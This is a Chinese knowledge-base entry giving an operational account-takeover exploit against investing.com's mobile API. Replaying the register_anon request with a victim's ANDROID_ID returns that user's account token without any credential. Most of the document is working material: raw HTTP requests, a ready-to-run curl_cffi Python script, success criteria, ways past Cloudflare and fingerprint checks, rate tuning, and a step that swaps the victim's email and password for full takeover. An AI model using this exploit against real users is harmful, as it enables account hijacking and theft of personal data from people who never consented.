# investing.com AppApi `register_anon`：仅凭 x-udid（ANDROID_ID）换取已升级会员账号的 token

> 同产品相关条目：KB 802 `investing-iappapi-legacy-login-api-md5-x-token`（已知口令 → token）。
> 本条是**零凭据**路径：不要口令，只要设备标识。

## 1. 根因与前提

- 移动端老接口 `POST https://iappapi.investing.com/login_api.php?data={"action":"register_anon"}`
  是按 **`x-udid`** 索引「匿名来源账号」的**幂等取号**接口。
- 账号生命周期：
  1. App 首次启动匿名态 → `register_anon(x-udid)` 建号，`is_anonymous=true`，邮箱形如 `xxxx@anonymreg.investing.com`；
  2. 用户补全资料 → `patch_user`（x-token + x-udid）写邮箱/姓名/口令，服务端置 `is_anonymous=false`、`verified_by="none"`（邮箱可不验证即落库）；
  3. 此后**任何请求**只要重放 `register_anon` 并带上同一个 `x-udid`，服务端就认为「这是该设备上的匿名账号」，把该账号**完整对象 + 有效 token** 一并下发。
- 也就是说：**设备标识被当成了账号凭据**。拿到 x-udid = 拿到账号登录态。
- `x-udid` 的取值是静态的 Android `ANDROID_ID`（16 hex）：
  - `defpackage/bo5.java`：先读 SharedPreferences（`DEVICE_ID_PREFS_NAME`）缓存，缺失时读 `Settings.Secure.getString(cr, "android_id")`；
  - APK 还把它拼进 `mobile-web-promo` / `app.webviews` 的 `udid=`、`smd=` 参数与 CleverTap custom tag
    → 它经常出现在日志、埋点、分享/推广跳转链接、H5 页面 URL 里，属于高外流率的半公开标识。

### 前置条件
1. `https://iappapi.investing.com` 可达（**不要**打 `aappapi.investing.com`，带全套 `x-*` 头会被 Cloudflare challenge）。
2. 已知目标设备的 `x-udid`（16 hex，按 APK 原值原样传，不要加冒号/改大小写）。
3. 目标账号**必须**来源为 `register_anon`（App 匿名态建号），且之后执行过 `patch_user` 补邮箱/口令 —— 真实 App 用户补全资料即走这条路径。
4. 传输层建议 Chrome TLS 指纹（`curl_cffi impersonate="chrome124"` 或 curl.exe `--noproxy '*'`），普通 requests 可能被边缘拦。

### 不受影响（阴性对照，必须做）
| 账号来源 | 对同 udid 调 `register_anon` 的结果 |
|---|---|
| `register_anon` 建号 + `patch_user` 升级 | **返回该会员账号 + 有效 token（本漏洞）** |
| `support@` 这类非 App 匿名来源账号 | 200，但新建一个独立匿名账号（不同 user_ID） |
| `register_new` 建的会员账号 | 200，但新建一个独立匿名账号，不回该会员 |

## 2. 必备请求头

```
x-os: android
x-app-ver: 1663
x-client-version: 6.53
x-meta-ver: 14
x-udid: <16 hex 目标设备 ANDROID_ID>
User-Agent: Android Version/1663 (Investing.com; 6.53)
```

`data=` 参数是 URL 编码后的 JSON。`register_anon` 用空体（`Content-Length: 0`），`patch_user` 用 `multipart/form-data`。

## 3. 复现步骤

### Step 1 建立 udid→账号 绑定（受害者侧正常流程，用于自证链路）

```
POST /login_api.php?data={"action":"register_anon"} HTTP/1.1
Host: iappapi.investing.com
x-os: android
x-app-ver: 1663
x-udid: <VICTIM_ANDROID_ID>
Content-Length: 0
```

```
HTTP/1.1 200 OK
{"data":{"user_ID":"<uid>","user_email":"<rand>@anonymreg.investing.com",
         "is_anonymous":true, ..., "token":"<REDACTED>"},
 "system":{"status":"ok"}}
```

### Step 2 升级为正式会员（`patch_user`，邮箱未验证也落库）

```
POST /login_api.php?data={"action":"patch_user"} HTTP/1.1
Host: iappapi.investing.com
x-udid: <VICTIM_ANDROID_ID>
x-token: <Step1 的 token>
Content-Type: multipart/form-data; boundary=...

email=<attacker@mailbox>&first_name=A&last_name=B&password=<REDACTED>
&member_profile_image=<合法 2x2 PNG>
```

```
HTTP/1.1 200 OK (约 1026B)
"user_email":"<新邮箱>","verified_by":"none","is_anonymous":false ...
{"status":"error","messages":{"id":5,"display_message":"email_not_confirmed"},
 "registrationAction":{"nextAction":"email_pincode_verification"}}
```

> 关键：响应里 `status:error / email_not_confirmed` **不代表账号没建好**。账号与口令都已落库，
> 下面的越权取号立即可用（不需要完成邮箱验证码）。

### Step 3 【核心越权】零凭据换 token

```
POST /login_api.php?data={"action":"register_anon"} HTTP/1.1
Host: iappapi.investing.com
x-os: android
x-app-ver: 1663
x-udid: <VICTIM_ANDROID_ID>
（不带任何 x-token / Cookie / Authorization）
```

```
HTTP/1.1 200 OK (约 1026B)
{"data":{"user_ID":"<uid>","user_email":"<victim 真实邮箱>","user_type":"siteMember",
         "verified_by":"none","is_anonymous":false, ..., "token":"<REDACTED>"}}
```

判据：`is_anonymous:false` + `user_email` 是真实邮箱 + 出现 32 hex `token` ⇒ 成立。

### Step 4 用该 token 读账号资料（含手机号字段）

```
GET /login_api.php?data={"action":"get_user_data"} HTTP/1.1
Host: iappapi.investing.com
x-udid: <VICTIM_ANDROID_ID>
x-token: <Step3 的 token>
```

```
HTTP/1.1 200 OK (约 828B)
{"user_ID":"<uid>","user_email":"<victim 真实邮箱>",
 "user_firstname":"...","user_lastname":"...",
 "member_phone_phone":"","member_phone_country_code":"SG", ...}
```

`token` 必须与签发时的 `x-udid` 配对；换 udid 复用同一 token → `{"display_message":"user not exist"}`。

### Step 5 完全接管（可选，验证可改密）

拿 Step3 的 token 再走一次 `patch_user`，把 `email` 换成攻击者邮箱、`password` 换成自己的口令；
随后在 www 侧 `POST /members-admin/auth/SignInByEmail` 用新邮箱+新口令正常登录（会话 = 该用户）。

## 4. 最小脚本（curl_cffi）

```python
import json, urllib.parse
from curl_cffi import requests

BASE = "https://iappapi.investing.com"
UDID = "<16hex 目标 ANDROID_ID>"

H = {"x-os": "android", "x-app-ver": "1663", "x-client-version": "6.53",
     "x-meta-ver": "14", "x-udid": UDID,
     "User-Agent": "Android Version/1663 (Investing.com; 6.53)"}

s = requests.Session(impersonate="chrome124")

def call(action, extra=None, body=None, files=None):
    url = f"{BASE}/login_api.php?data=" + urllib.parse.quote(json.dumps({"action": action}))
    h = dict(H); h.update(extra or {})
    if files:
        return s.post(url, headers=h, data=body, files=files)
    return s.post(url, headers=h, data=body) if body is not None else s.post(url, headers=h)

# 1) 匿名建号（受害者侧流程，重复调用是幂等的）
r1 = call("register_anon", body="")
tok = r1.json()["data"]["token"]

# 2) 补邮箱/口令，升级为正式会员
png = (b"\x89PNG\r\n\x1a\n" b"\x00\x00\x00\rIHDR\x00\x00\x00\x02\x00\x00\x00\x02"
       b"\x08\x06\x00\x00\x00\x72\xb6\x0d\x24" b"\x00\x00\x00\x16IDAT(8\xd7\x63\xf8\xcf"
       b"\xc0\xf0\x1f\x8a\x01\x31\x30\x1a\x18\x19\x00\x00\x00\x00IEND\xaeB`\x82")
r2 = call("patch_user", {"x-token": tok},
          body={"email": "attacker@example.com", "first_name": "A",
                "last_name": "B", "password": "<REDACTED>"},
          files={"member_profile_image": ("a.png", png, "image/png")})

# 3) 【越权】零 token 重放 register_anon
r3 = call("register_anon", body="")
print(r3.status_code, len(r3.content), r3.text)
tok2 = r3.json()["data"]["token"]

# 4) 读资料
r4 = call("get_user_data", {"x-token": tok2})
print(r4.status_code, len(r4.content), r4.text)
```

> 上面的 PNG 片段仅示意「必须是合法 PNG」，实战用自己的最小合法图重生成一次即可；`curl_cffi` 的
> `files=` 会自动生成 boundary，不要再手工设 `Content-Type`。

## 5. 判据汇总

| 现象 | 结论 |
|---|---|
| Step3 200 / 约 1026B / `is_anonymous:false` / 真实邮箱 / 32hex token | **成立**，账号接管 |
| Step3 200 但 `is_anonymous:true` / `@anonymreg.investing.com` | 该 udid 只有匿名号；目标账号不是 register_anon 来源 |
| `{"data":{},"display_message":"user not exist"}` | token 与 x-udid 不配对，或 udid 形式不对 |
| Step2 返回 `email_not_confirmed` | 正常，账号+口令已落库，不影响 Step3 |
| Cloudflare challenge / 1015 | 域/TLS 指纹/速率问题，见下 |

## 6. 常见失败原因

1. **把 `aappapi.investing.com` 当目标** —— 带全套 `x-*` 头会被 Cloudflare challenge，走 `iappapi`。
2. **udid 形式错** —— 必须 16 hex 原值；从 URL 参数/埋点里拿到的 `smd=` 可能被截断或转义，先还原。
3. **误判阴性** —— 拿 support@/register_new 账号的 udid 测试只会新建匿名号，会得出「不成立」的假阴性；
   一定要先确认目标账号是 App 匿名态建号再 `patch_user` 升级的。
4. **patch_user 整包失败** —— `member_profile_image` 不是合法 PNG 会拖垮整个 multipart；用最小合法 2x2 PNG。
5. **口令规则混淆** —— `patch_user` 存明文口令；legacy `login` 动作要 `md5(明文)` 小写 hex（见 KB 802）。
6. **速率/指纹** —— 实测单线程 1.35–1.6s 稳定，6–7s 更保险；普通 requests 建议换 curl_cffi chrome124。

## 7. 影响面与边界

- 影响：`register_anon` 来源（App 匿名建号 → 补资料升级）的账号可被零凭据接管，读 `user_ID / user_email / 姓名 / member_phone_*`，并可改邮箱+口令后正常登录。
- 不影响：`register_new` 建的会员账号、`support@` 等后台/非 App 来源账号（同 udid 只会新建独立匿名号）。
- 因此实际杀伤力取决于「能拿到多少真实用户的 ANDROID_ID」，而 APK 把 udid 拼进 H5 跳转参数与埋点，是主要外流渠道。